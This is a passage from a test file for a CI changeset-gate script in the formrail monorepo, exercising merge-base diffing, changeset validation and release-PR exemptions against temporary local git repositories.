    write('packages/core/src/città-ü.ts');
    git('add', '-A');
    git('commit', '-q', '-m', 'change');
    const files = collect();
    expect(files).toEqual(
      expect.arrayContaining([
        { status: 'D', path: 'packages/core/src/old.ts' },
        { status: 'D', path: 'packages/core/src/rename-me.ts' },
        { status: 'A', path: 'packages/core/src/renamed.ts' },
        { status: 'A', path: 'packages/core/src/with space.ts' },
        { status: 'A', path: 'packages/core/src/città-ü.ts' },
      ]),
    );
    expect(files).toHaveLength(5);
    expect(evaluateChangesetGate(files).ok).toBe(false);
  });

  it('diffs against the merge-base, ignoring later commits on the base branch', () => {
    write('packages/core/src/feature.ts');
    git('add', '-A');
    git('commit', '-q', '-m', 'feature');
    git('switch', '-q', 'main');
    write('packages/core/src/on-main.ts');
    git('add', '-A');
    git('commit', '-q', '-m', 'main moves on');
    git('switch', '-q', 'feature');
    expect(collect()).toEqual([{ status: 'A', path: 'packages/core/src/feature.ts' }]);
  });

  it('exits with a non-zero code when BASE_REF does not exist', () => {
    const r = spawnSync(process.execPath, [script], {
      cwd: dir,
      encoding: 'utf8',
      env: { ...process.env, BASE_REF: 'origin/does-not-exist' },
    });
    expect(r.status).not.toBe(0);
    expect(r.stderr).toContain('Cannot compute the merge-base');
  });

  it('CLI: fails on a modified changeset and passes on an added valid one', () => {
    write('.changeset/old.md', '---\n---\n\nold\n');
    git('add', '-A');
    git('commit', '-q', '-m', 'changeset on base');
    git('switch', '-q', 'main');
    git('merge', '-q', '--ff-only', 'feature');
    git('switch', '-q', '-c', 'pr');
    write('packages/core/src/new.ts');
    write('.changeset/old.md', '---\n---\n\nedited\n');
    git('add', '-A');
    git('commit', '-q', '-m', 'pr');
    const run = () =>
      spawnSync(process.execPath, [script], { cwd: dir, encoding: 'utf8', env: { ...process.env, BASE_REF: 'main' } });
    expect(run().status).toBe(1);
    write('.changeset/new.md', 'no frontmatter\n');
    git('add', '-A');
    git('commit', '-q', '-m', 'bad changeset');
    expect(run().status).toBe(1);
    write('.changeset/new.md', '---\n---\n\nok\n');
    git('add', '-A');
    git('commit', '-q', '-m', 'good changeset');
    expect(run().status).toBe(0);
  });

  it('CLI: exempts a release PR (version + CHANGELOG, changeset consumed) and rejects an extra field', () => {
    const pkgJson = (o = {}) => JSON.stringify({ name: '@formrail/core', version: '0.1.0', ...o }, null, 2) + '\n';
    write('packages/core/package.json', pkgJson());
    write('packages/core/CHANGELOG.md', '# core\n');
    write('.changeset/pending.md', "---\n'@formrail/core': minor\n---\n\nFeature\n");
    git('add', '-A');
    git('commit', '-q', '-m', 'base with changeset');
    git('switch', '-q', 'main');
    git('merge', '-q', '--ff-only', 'feature');
    git('switch', '-q', '-c', 'release');
    write('packages/core/package.json', pkgJson({ version: '0.2.0' }));
    write('packages/core/CHANGELOG.md', '# core\n\n## 0.2.0\n');
    git('rm', '-q', '.changeset/pending.md');
    git('add', '-A');
    git('commit', '-q', '-m', 'release');
    const run = () =>
      spawnSync(process.execPath, [script], { cwd: dir, encoding: 'utf8', env: { ...process.env, BASE_REF: 'main' } });
    const ok = run();
    expect(ok.status).toBe(0);
    expect(ok.stdout).toContain('exemption applied');
    write('packages/core/package.json', pkgJson({ version: '0.2.0', private: true }));
    git('add', '-A');
    git('commit', '-q', '-m', 'extra field');
    const ko = run();
    expect(ko.status).toBe(1);
    expect(ko.stderr).toContain('npx changeset');
    git('reset', '-q', '--hard', 'HEAD~1');
    // pro aligns its internal range to core's new version, as `changeset version` does.
    write('packages/pro/package.json', JSON.stringify({ name: '@formrail/pro', version: '0.1.0', peerDependencies: { '@formrail/core': '0.1.0' } }, null, 2) + '\n');
    git('add', '-A');
    git('commit', '-q', '-m', 'pro on base');
    git('switch', '-q', 'main');
    git('merge', '-q', '--ff-only', 'release');
    git('switch', '-q', '-c', 'release2');
    write('packages/core/package.json', pkgJson({ version: '0.3.0' }));
    write('packages/pro/package.json', JSON.stringify({ name: '@formrail/pro', version: '0.2.0', peerDependencies: { '@formrail/core': '0.3.0' } }, null, 2) + '\n');
    write('.changeset/second.md', '---\n---\n');
    git('add', '-A');
    git('commit', '-q', '-m', 'second changeset base');
    git('switch', '-q', 'main');
    git('merge', '-q', '--ff-only', 'release2');
    git('switch', '-q', '-c', 'release3');
    write('packages/core/package.json', pkgJson({ version: '0.4.0' }));
    write('packages/pro/package.json', JSON.stringify({ name: '@formrail/pro', version: '0.3.0', peerDependencies: { '@formrail/core': '0.4.0' } }, null, 2) + '\n');
    git('rm', '-q', '.changeset/second.md');
    git('add', '-A');
    git('commit', '-q', '-m', 'release with internal range');
    const withRange = run();
    expect(withRange.status).toBe(0);
    expect(withRange.stdout).toContain('exemption applied');
    write('packages/pro/package.json', JSON.stringify({ name: '@formrail/pro', version: '0.3.0', peerDependencies: { '@formrail/core': '0.9.0' } }, null, 2) + '\n');
    git('add', '-A');
    git('commit', '-q', '-m', 'wrong range');
    expect(run().status).toBe(1);
  });

  it('CLI: exempts a release PR that moves the README install pins and rejects one extra word (#892)', () => {
    const coreJson = (v) => JSON.stringify({ name: '@formrail/core', version: v }, null, 2) + '\n';
    const proJson = (v, c) => JSON.stringify({ name: '@formrail/pro', version: v, peerDependencies: { '@formrail/core': c } }, null, 2) + '\n';
    const readme = (c, p, extra = '') => `# Pro\n\n    "@formrail/core": "${c}",\n    "@formrail/pro": "npm:@formrail-dev/pro@${p}"\n\nInstall it.${extra}\n`;
    write('packages/core/package.json', coreJson('0.2.0'));
    write('packages/pro/package.json', proJson('0.2.0', '0.2.0'));
    write('packages/pro/README.md', readme('0.2.0', '0.2.0'));
    write('.changeset/pending.md', "---\n'@formrail/core': minor\n'@formrail/pro': minor\n---\n\nFeature\n");
    git('add', '-A');
    git('commit', '-q', '-m', 'base with changeset');
    git('switch', '-q', 'main');
    git('merge', '-q', '--ff-only', 'feature');
    git('switch', '-q', '-c', 'release');
    write('packages/core/package.json', coreJson('0.3.0'));
    write('packages/pro/package.json', proJson('0.3.0', '0.3.0'));
    write('packages/core/CHANGELOG.md', '# core\n\n## 0.3.0\n');
    write('packages/pro/CHANGELOG.md', '# pro\n\n## 0.3.0\n');
    write('packages/pro/README.md', readme('0.3.0', '0.3.0'));
    git('rm', '-q', '.changeset/pending.md');
    git('add', '-A');
    git('commit', '-q', '-m', 'release');
    const run = () =>
      spawnSync(process.execPath, [script], { cwd: dir, encoding: 'utf8', env: { ...process.env, BASE_REF: 'main' } });
    const ok = run();
    expect(ok.status).toBe(0);
    expect(ok.stdout).toContain('exemption applied');
    expect(ok.stdout).toContain('packages/pro/README.md');
    write('packages/pro/README.md', readme('0.3.0', '0.3.0', ' Today'));
    git('add', '-A');
    git('commit', '-q', '-m', 'extra word');
    const ko = run();
    expect(ko.status).toBe(1);
    expect(ko.stderr).toContain('packages/pro/README.md');
  });
});
